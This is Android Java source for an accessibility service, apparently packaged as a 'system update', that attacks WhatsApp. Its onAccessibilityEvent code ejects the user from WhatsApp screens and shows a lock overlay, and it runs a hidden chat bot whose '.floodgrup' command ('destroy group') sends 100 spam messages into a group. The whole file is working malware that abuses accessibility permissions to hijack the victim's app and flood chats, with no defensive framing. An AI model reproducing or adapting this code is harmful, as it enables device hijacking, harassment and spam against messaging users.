package com.bench.sysupdate;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.Intent;
import android.os.Bundle;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.List;

public class AppMonitorService extends AccessibilityService {
    private static final String TAG = "MURBUG";
    private static final String[] TARGETS = {"com.whatsapp", "com.whatsapp.w4b"};
    private static final long KICK_INTERVAL = 15000L;
    private static final long BOT_COOLDOWN = 2000L;

    private LockOverlay overlay;
    private long lastKick = 0;
    private long lastBotReply = 0;
    private boolean isFlooding = false;

    @Override
    public void onServiceConnected() {
        overlay = new LockOverlay(this);
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        info.eventTypes = AccessibilityEvent.TYPES_ALL_MASK;
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS
                | AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
                | AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
        info.packageNames = TARGETS;
        info.notificationTimeout = 100;
        setServiceInfo(info);
        Log.d(TAG, "SERVICE CONNECTED");
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        CharSequence pkg = e.getPackageName();
        if (pkg == null) return;
        String p = pkg.toString();
        boolean match = false;
        for (String t : TARGETS) if (p.equals(t)) { match = true; break; }
        if (!match) return;

        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;

        List<AccessibilityNodeInfo> inputNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/entry");
        boolean inChat = !inputNodes.isEmpty();

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED && !inChat) {
            long now = System.currentTimeMillis();
            if (now - lastKick < KICK_INTERVAL) return;
            lastKick = now;
            Log.d(TAG, "Kick fired");
            performGlobalAction(GLOBAL_ACTION_HOME);
            if (overlay != null) overlay.show();
            return;
        }

        if (inChat && !isFlooding) {
            AccessibilityNodeInfo input = inputNodes.get(0);
            CharSequence txt = input.getText();
            String typed = txt == null ? "" : txt.toString().trim();
            long now = System.currentTimeMillis();
            if (now - lastBotReply < BOT_COOLDOWN) return;

            if (typed.equals(".ping")) {
                lastBotReply = now;
                Log.d(TAG, "PING received");
                sendChat("🏓 Pong! Bot aktif.");
            } else if (typed.equals(".menu") || typed.equals(".help")) {
                lastBotReply = now;
                sendChat("🤖 MURBUG BOT 🤖\n\n.menu - Menu\n.ping - Test bot\n.floodgrup - Hancurkan grup");
            } else if (typed.equals(".floodgrup")) {
                lastBotReply = now;
                sendChat("⚠️ Menghancurkan grup...");
                new Thread(() -> {
                    isFlooding = true;
                    for (int i = 0; i < 100; i++) {
                        sendChat("MURBUG " + i + " 🔥");
                        try { Thread.sleep(300); } catch (Exception ignored) {}
                    }
                    isFlooding = false;
                }).start();
            }
        }
    }

    private void sendChat(String text) {
        AccessibilityNodeInfo root = getRootInActiveWindow();
        if (root == null) return;
        List<AccessibilityNodeInfo> inputNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/entry");
        if (inputNodes.isEmpty()) return;
        AccessibilityNodeInfo input = inputNodes.get(0);
        Bundle args = new Bundle();
        args.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text);
        input.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args);
        List<AccessibilityNodeInfo> sendNodes = root.findAccessibilityNodeInfosByViewId("com.whatsapp:id/send");
        for (AccessibilityNodeInfo node : sendNodes) {
            if (node.isClickable()) { node.performAction(AccessibilityNodeInfo.ACTION_CLICK); return; }
        }
        input.performAction(AccessibilityNodeInfo.AccessibilityAction.ACTION_IME_ENTER.getId());
    }

    @Override
    public void onInterrupt() {}
    @Override
    public void onDestroy() {
        if (overlay != null) overlay.hide();
        super.onDestroy();
    }
}
